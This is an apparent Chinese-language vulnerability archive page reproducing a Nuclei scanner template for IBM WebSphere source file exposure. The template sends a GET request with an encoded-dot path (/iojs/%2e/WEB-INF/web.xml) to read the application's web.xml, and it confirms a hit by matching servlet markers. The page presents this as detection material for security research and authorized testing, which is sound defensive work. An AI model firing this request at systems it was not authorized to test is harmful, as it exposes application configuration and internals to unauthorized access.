---
title: 'ibm-websphere-xml: IBM WebSphere Application - Source File Exposure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: IBM WebSphere Application
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ibm-websphere-xml.yaml
biupoc_url: https://poc.biu.life/ti/7KjvCAmn3eCzoxOfrNmdECvMmdRx7op1mSXe86bDZUXqCZgkhXiFO6KZInMiU01uFfF-fHExGh6tv3SaTpMh02RlkoLVpsa8j_FgG6KQeDRkZ2nNRtM1ng
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7274
- https://www.invicti.com/web-application-vulnerabilities/ibm-websphere-weblogic-application-source-file-exposure
- https://www.ibm.com/support/pages/pk81387-7001-possible-application-source-file-exposure
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9d9f228579c1a1cb0599da95783d884b9f08167f+34
- https://www.ibm.com/support/pages/security-bulletin-websphere-application-server-vulnerable-information-exposure-vulnerability-cve-2020-4643
---

# ibm-websphere-xml: IBM WebSphere Application - Source File Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7KjvCAmn3eCzoxOfrNmdECvMmdRx7op1mSXe86bDZUXqCZgkhXiFO6KZInMiU01uFfF-fHExGh6tv3SaTpMh02RlkoLVpsa8j_FgG6KQeDRkZ2nNRtM1ng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：IBM WebSphere Application
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Disclose application specific files contained within the war file, including files under the web-inf and meta-inf directories.

## PoC

```yaml
id: ibm-websphere-xml

info:
  name: IBM WebSphere Application - Source File Exposure
  author: r3nz0
  severity: medium
  description: |
    Disclose application specific files contained within the war file, including files under the web-inf and meta-inf directories.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/ibm-websphere-weblogic-application-source-file-exposure/
  classification:
    cwe-id: CWE-219
  metadata:
    verified: true
    max-request: 1
  tags: ibm,websphere,exposure,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/iojs/%2e/WEB-INF/web.xml"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "</web-app>"
          - "<servlet>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b3654c772f129cda884cba23dbdd6eceb67cf2da3b40b756dd8682590ce9f9c0022069ed91c641be331ef9ddc01e45ca2dde398ac6926fd8284a77f66572a5a1f99e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ibm-websphere-xml-ibm-websphere-application-source-file-exposure.yaml`](../../pocs/2025/2025_ibm-websphere-xml-ibm-websphere-application-source-file-exposure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/ibm-websphere-xml.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7274
- https://www.invicti.com/web-application-vulnerabilities/ibm-websphere-weblogic-application-source-file-exposure
- https://www.ibm.com/support/pages/pk81387-7001-possible-application-source-file-exposure
- https://github.com/projectdiscovery/nuclei-templates/commits?after=9d9f228579c1a1cb0599da95783d884b9f08167f+34
- https://www.ibm.com/support/pages/security-bulletin-websphere-application-server-vulnerable-information-exposure-vulnerability-cve-2020-4643
